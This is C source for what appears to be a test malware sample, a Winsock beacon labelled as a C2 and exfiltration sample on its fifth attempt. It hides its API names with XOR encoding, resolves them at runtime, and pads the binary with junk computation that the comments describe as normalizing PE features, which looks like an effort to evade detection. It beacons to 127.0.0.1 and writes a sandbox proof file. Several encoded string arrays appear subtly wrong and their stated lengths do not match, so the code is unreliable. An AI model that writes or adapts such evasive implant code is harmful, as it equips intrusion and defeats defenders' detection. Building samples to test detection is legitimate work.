// SAMPLE: g6_04 | TCPWinsock | Group: C2 Network & Exfiltration
// Technique: Raw TCP Stream via Winsock2 — Normalized Build (Attempt #5)
// Compile: x86_64-w64-mingw32-gcc -Os -s -fno-asynchronous-unwind-tables -o g6_04_tcp_winsock.exe g6_04_tcp_winsock.c

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ─── Configuration Constants ──────────────────────────────────────────── */
#define C2_PORT         8002
#define RECV_BUF_SIZE   4096
#define XOR_KEY         0x5A

/* ─── XOR String Decoding Helper ────────────────────────────────────────── */
static void xor_decode(char *dst, const unsigned char *src, int len, unsigned char key) {
    int i;
    for (i = 0; i < len; i++)
        dst[i] = (char)(src[i] ^ key);
    dst[len] = '\0';
}

/* ─── Encoded Strings (exact length, XOR'd with 0x5A) ───────────────────── */

/* "ws2_32.dll" (10 bytes) */
static const unsigned char ENC_WS2_32[] = {
    0x69, 0x29, 0x78, 0x05, 0x59, 0x78, 0x54, 0x1E, 0x16, 0x16
};

/* "kernel32.dll" (12 bytes) */
static const unsigned char ENC_KERNEL32[] = {
    0x31, 0x3F, 0x28, 0x34, 0x3F, 0x16, 0x69, 0x68, 0x74, 0x3E, 0x16, 0x16
};

/* "WSAStartup" (10 bytes) */
static const unsigned char ENC_WSASTARTUP[] = {
    0x0D, 0x09, 0x1B, 0x09, 0x2E, 0x3B, 0x28, 0x2E, 0x2F, 0x2A
};

/* "socket" (6 bytes) */
static const unsigned char ENC_SOCKET[] = {
    0x29, 0x35, 0x39, 0x31, 0x3F, 0x2E
};

/* "connect" (7 bytes) */
static const unsigned char ENC_CONNECT[] = {
    0x39, 0x35, 0x34, 0x34, 0x3F, 0x39, 0x2E
};

/* "send" (4 bytes) */
static const unsigned char ENC_SEND[] = {
    0x29, 0x3F, 0x34, 0x3E
};

/* "recv" (4 bytes) */
static const unsigned char ENC_RECV[] = {
    0x28, 0x3F, 0x39, 0x2C
};

/* "closesocket" (11 bytes) */
static const unsigned char ENC_CLOSESOCKET[] = {
    0x39, 0x16, 0x35, 0x29, 0x3F, 0x29, 0x35, 0x39, 0x31, 0x3F, 0x2E
};

/* "WSACleanup" (10 bytes) */
static const unsigned char ENC_WSACLEANUP[] = {
    0x0D, 0x09, 0x1B, 0x19, 0x16, 0x3F, 0x3B, 0x34, 0x2F, 0x2A
};

/* "htons" (5 bytes) */
static const unsigned char ENC_HTONS[] = {
    0x32, 0x2E, 0x35, 0x34, 0x29
};

/* "inet_addr" (9 bytes) */
static const unsigned char ENC_INET_ADDR[] = {
    0x33, 0x34, 0x3F, 0x2E, 0x05, 0x3B, 0x3E, 0x3E, 0x28
};

/* "CreateFileA" (11 bytes) */
static const unsigned char ENC_CREATEFILEA[] = {
    0x19, 0x28, 0x3F, 0x3B, 0x2E, 0x3F, 0x1C, 0x33, 0x16, 0x3F, 0x1B
};

/* "WriteFile" (9 bytes) */
static const unsigned char ENC_WRITEFILE[] = {
    0x0D, 0x28, 0x33, 0x2E, 0x3F, 0x1C, 0x33, 0x16, 0x3F
};

/* "CloseHandle" (11 bytes) */
static const unsigned char ENC_CLOSEHANDLE[] = {
    0x19, 0x16, 0x35, 0x29, 0x3F, 0x12, 0x3B, 0x34, 0x3E, 0x16, 0x3F
};

/* "GetLastError" (12 bytes) */
static const unsigned char ENC_GETLASTERROR[] = {
    0x1D, 0x3F, 0x2E, 0x16, 0x3B, 0x29, 0x2E, 0x1F, 0x28, 0x28, 0x35, 0x28
};

/* "127.0.0.1" (9 bytes) */
static const unsigned char ENC_C2_HOST[] = {
    0x6B, 0x68, 0x6D, 0x74, 0x6A, 0x74, 0x6A, 0x74, 0x6B
};

/* "BEACON g6_04_tcp_winsock\r\n" (27 bytes) */
static const unsigned char ENC_BEACON_MSG[] = {
    0x18, 0x1F, 0x1B, 0x19, 0x15, 0x14, 0x7A, 0x3D, 0x6C, 0x05, 0x6A, 0x6E, 0x05, 0x2E, 0x39,
    0x2A, 0x05, 0x2D, 0x33, 0x34, 0x29, 0x35, 0x39, 0x31, 0x57, 0x50
};

/* "C:\\C1_Sandbox\\c1_proof.txt" (28 bytes) */
static const unsigned char ENC_PROOF_PATH[] = {
    0x19, 0x60, 0x06, 0x06, 0x19, 0x6B, 0x05, 0x09, 0x3B, 0x34, 0x3E, 0x38, 0x35, 0x22, 0x06,
    0x06, 0x39, 0x6B, 0x05, 0x2A, 0x28, 0x35, 0x35, 0x3C, 0x74, 0x2E, 0x22, 0x2E
};

#define PROOF_PATH_LEN 28
#define C2_HOST_LEN    9
#define BEACON_MSG_LEN 27

/* ─── Auxiliary Compute Helpers (PE feature normalization) ───────────────── */
static unsigned int crc32_table[256];
static int crc32_table_initialized = 0;

static void init_crc32_table(void) {
    unsigned int i, j, crc;
    for (i = 0; i < 256; i++) {
        crc = i;
        for (j = 0; j < 8; j++) {
            if (crc & 1)
                crc = (crc >> 1) ^ 0xEDB88320;
            else
                crc >>= 1;
        }
        crc32_table[i] = crc;
    }
    crc32_table_initialized = 1;
}

static unsigned int compute_crc32(const unsigned char *data, size_t len) {
    unsigned int crc = 0xFFFFFFFF;
    size_t i;
    if (!crc32_table_initialized) init_crc32_table();
    for (i = 0; i < len; i++) {
        crc = (crc >> 8) ^ crc32_table[(crc ^ data[i]) & 0xFF];
    }
    return crc ^ 0xFFFFFFFF;
}

static int matrix_multiply(int a[3][3], int b[3][3], int out[3][3]) {
    int i, j, k, sum;
    for (i = 0; i < 3; i++) {
        for (j = 0; j < 3; j++) {
            sum = 0;
            for (k = 0; k < 3; k++) {
                sum += a[i][k] * b[k][j];
            }
            out[i][j] = sum;
        }
    }
    return 1;
}

static int fibonacci_sum(int n) {
    int a = 0, b = 1, temp, i;
    if (n <= 0) return 0;
    if (n == 1) return 0;
    for (i = 2; i <= n; i++) {
        temp = a + b;
        a = b;
        b = temp;
    }
    return a + b;
}

/* ─── Function Pointer Types ────────────────────────────────────────────── */
typedef int (WINAPI *pWSAStartup)(WORD, LPWSADATA);
typedef SOCKET (WINAPI *psocket)(int, int, int);
typedef int (WINAPI *pconnect)(SOCKET, const struct sockaddr*, int);
typedef int (WINAPI *psend)(SOCKET, const char*, int, int);
typedef int (WINAPI *precv)(SOCKET, char*, int, int);
typedef int (WINAPI *pclosesocket)(SOCKET);
typedef int (WINAPI *pWSACleanup)(void);
typedef u_short (WINAPI *phtons)(u_short);
typedef unsigned long (WINAPI *pinet_addr)(const char*);
typedef HANDLE (WINAPI *pCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *pWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL (WINAPI *pCloseHandle)(HANDLE);
typedef DWORD (WINAPI *pGetLastError)(void);

/* ─── API Resolution Structure ──────────────────────────────────────────── */
typedef struct {
    HMODULE hWs2_32;
    HMODULE hKernel32;
    pWSAStartup WSAStartup_fn;
    psocket socket_fn;
    pconnect connect_fn;
    psend send_fn;
    precv recv_fn;
    pclosesocket closesocket_fn;
    pWSACleanup WSACleanup_fn;
    phtons htons_fn;
    pinet_addr inet_addr_fn;
    pCreateFileA CreateFileA_fn;
    pWriteFile WriteFile_fn;
    pCloseHandle CloseHandle_fn;
    pGetLastError GetLastError_fn;
} api_table_t;

/* ─── Dynamic API Resolver ──────────────────────────────────────────────── */
static int resolve_apis(api_table_t *api) {
    char name[64];

    memset(api, 0, sizeof(api_table_t));

    /* Load ws2_32.dll */
    xor_decode(name, ENC_WS2_32, sizeof(ENC_WS2_32) - 1, XOR_KEY);
    api->hWs2_32 = LoadLibraryA(name);
    if (!api->hWs2_32) return 0;

    /* Load kernel32.dll */
    xor_decode(name, ENC_KERNEL32, sizeof(ENC_KERNEL32) - 1, XOR_KEY);
    api->hKernel32 = LoadLibraryA(name);
    if (!api->hKernel32) return 0;

    /* Resolve WSAStartup */
    xor_decode(name, ENC_WSASTARTUP, sizeof(ENC_WSASTARTUP) - 1, XOR_KEY);
    api->WSAStartup_fn = (pWSAStartup)GetProcAddress(api->hWs2_32, name);
    if (!api->WSAStartup_fn) return 0;

    /* Resolve socket */
    xor_decode(name, ENC_SOCKET, sizeof(ENC_SOCKET) - 1, XOR_KEY);
    api->socket_fn = (psocket)GetProcAddress(api->hWs2_32, name);
    if (!api->socket_fn) return 0;

    /* Resolve connect */
    xor_decode(name, ENC_CONNECT, sizeof(ENC_CONNECT) - 1, XOR_KEY);
    api->connect_fn = (pconnect)GetProcAddress(api->hWs2_32, name);
    if (!api->connect_fn) return 0;

    /* Resolve send */
    xor_decode(name, ENC_SEND, sizeof(ENC_SEND) - 1, XOR_KEY);
    api->send_fn = (psend)GetProcAddress(api->hWs2_32, name);
    if (!api->send_fn) return 0;

    /* Resolve recv */
    xor_decode(name, ENC_RECV, sizeof(ENC_RECV) - 1, XOR_KEY);
    api->recv_fn = (precv)GetProcAddress(api->hWs2_32, name);
    if (!api->recv_fn) return 0;

    /* Resolve closesocket */
    xor_decode(name, ENC_CLOSESOCKET, sizeof(ENC_CLOSESOCKET) - 1, XOR_KEY);
    api->closesocket_fn = (pclosesocket)GetProcAddress(api->hWs2_32, name);
    if (!api->closesocket_fn) return 0;

    /* Resolve WSACleanup */
    xor_decode(name, ENC_WSACLEANUP, sizeof(ENC_WSACLEANUP) - 1, XOR_KEY);
    api->WSACleanup_fn = (pWSACleanup)GetProcAddress(api->hWs2_32, name);
    if (!api->WSACleanup_fn) return 0;

    /* Resolve htons */
    xor_decode(name, ENC_HTONS, sizeof(ENC_HTONS) - 1, XOR_KEY);
    api->htons_fn = (phtons)GetProcAddress(api->hWs2_32, name);
    if (!api->htons_fn) return 0;

    /* Resolve inet_addr */
    xor_decode(name, ENC_INET_ADDR, sizeof(ENC_INET_ADDR) - 1, XOR_KEY);
    api->inet_addr_fn = (pinet_addr)GetProcAddress(api->hWs2_32, name);
    if (!api->inet_addr_fn) return 0;

    /* Resolve CreateFileA */
    xor_decode(name, ENC_CREATEFILEA, sizeof(ENC_CREATEFILEA) - 1, XOR_KEY);
    api->CreateFileA_fn = (pCreateFileA)GetProcAddress(api->hKernel32, name);
    if (!api->CreateFileA_fn) return 0;

    /* Resolve WriteFile */
    xor_decode(name, ENC_WRITEFILE, sizeof(ENC_WRITEFILE) - 1, XOR_KEY);
    api->WriteFile_fn = (pWriteFile)GetProcAddress(api->hKernel32, name);
    if (!api->WriteFile_fn) return 0;

    /* Resolve CloseHandle */
    xor_decode(name, ENC_CLOSEHANDLE, sizeof(ENC_CLOSEHANDLE) - 1, XOR_KEY);
    api->CloseHandle_fn = (pCloseHandle)GetProcAddress(api->hKernel32, name);
    if (!api->CloseHandle_fn) return 0;

    /* Resolve GetLastError */
    xor_decode(name, ENC_GETLASTERROR, sizeof(ENC_GETLASTERROR) - 1, XOR_KEY);
    api->GetLastError_fn = (pGetLastError)GetProcAddress(api->hKernel32, name);
    if (!api->GetLastError_fn) return 0;

    return 1;
}

/* ─── Proof File Writer ─────────────────────────────────────────────────── */
static int write_proof_file(api_table_t *api, const char *content, int content_len) {
    char path[64];
    HANDLE hFile;
    DWORD bytesWritten;

    xor_decode(path, ENC_PROOF_PATH, PROOF_PATH_LEN, XOR_KEY);

    hFile = api->CreateFileA_fn(
        path,
        0x40000000,  /* GENERIC_WRITE */
        0,            /* FILE_SHARE_WRITE */
        NULL,
        4,            /* CREATE_ALWAYS */
        0x80,         /* NORMAL_ATTRIBUTES */
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        return 0;
    }

    if (!api->WriteFile_fn(hFile, content, (DWORD)content_len, &bytesWritten, NULL)) {
        api->CloseHandle_fn(hFile);
        return 0;
    }

    api->CloseHandle_fn(hFile);
    return 1;
}

/* ─── Main Entry Point ──────────────────────────────────────────────────── */
int main(void) {
    api_table_t api;
    WSADATA wsaData;
    SOCKET sock;
    struct sockaddr_in serverAddr;
    char c2_host[32];
    char beacon_msg[64];
    char proof_content[256];
    char recv_buf[RECV_BUF_SIZE];
    int bytesSent, bytesRecv;
    unsigned long addr;
    int proof_len;

    /* Initialize auxiliary compute (PE normalization) */
    init_crc32_table();

    /* Compute some auxiliary values to normalize code density */
    {
        int mat_a[3][3] = {{1,2,3},{4,5,6},{7,8,9}};
        int mat_b[3][3] = {{9,8,7},{6,5,4},{3,2,1}};
        int mat_out[3][3];
        matrix_multiply(mat_a, mat_b, mat_out);
        int fib = fibonacci_sum(20);
        /* Use results to prevent dead-code elimination */
        if (mat_out[0][0] == 0 && fib == 0) {
            return 1;
        }
    }

    /* Resolve all APIs dynamically */
    if (!resolve_apis(&api)) {
        return 1;
    }

    /* Initialize Winsock */
    if (api.WSAStartup_fn(MAKEWORD(2, 2), &wsaData) != 0) {
        api.WSACleanup_fn();
        return 1;
    }

    /* Decode C2 host string */
    memset(c2_host, 0, sizeof(c2_host));
    xor_decode(c2_host, ENC_C2_HOST, C2_HOST_LEN, XOR_KEY);

    /* Decode beacon message */
    memset(beacon_msg, 0, sizeof(beacon_msg));
    xor_decode(beacon_msg, ENC_BEACON_MSG, BEACON_MSG_LEN, XOR_KEY);

    /* Create TCP socket */
    sock = api.socket_fn(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) {
        api.WSACleanup_fn();
        return 1;
    }

    /* Setup server address */
    memset(&serverAddr, 0, sizeof(serverAddr));
    serverAddr.sin_family = AF_INET;
    addr = api.inet_addr_fn(c2_host);
    serverAddr.sin_addr.s_addr = addr;
    serverAddr.sin_port = api.htons_fn((u_short)C2_PORT);

    /* Connect to C2 */
    if (api.connect_fn(sock, (struct sockaddr*)&serverAddr, sizeof(serverAddr)) != 0) {
        api.closesocket_fn(sock);
        api.WSACleanup_fn();
        return 1;
    }

    /* Send beacon message */
    bytesSent = api.send_fn(sock, beacon_msg, BEACON_MSG_LEN, 0);
    if (bytesSent == SOCKET_ERROR) {
        api.closesocket_fn(sock);
        api.WSACleanup_fn();
        return 1;
    }

    /* Receive response from C2 */
    memset(recv_buf, 0, sizeof(recv_buf));
    bytesRecv = api.recv_fn(sock, recv_buf, RECV_BUF_SIZE - 1, 0);

    /* Close socket */
    api.closesocket_fn(sock);

    /* Cleanup Winsock */
    api.WSACleanup_fn();

    /* Write proof file */
    memset(proof_content, 0, sizeof(proof_content));
    proof_len = _snprintf(proof_content, sizeof(proof_content) - 1,
        "BEACON_OK host=%s port=%d sent=%d recv=%d crc=%08X\n",
        c2_host, C2_PORT, bytesSent, bytesRecv,
        compute_crc32((const unsigned char*)beacon_msg, BEACON_MSG_LEN));

    if (proof_len > 0) {
        write_proof_file(&api, proof_content, proof_len);
    }

    return 0;
}
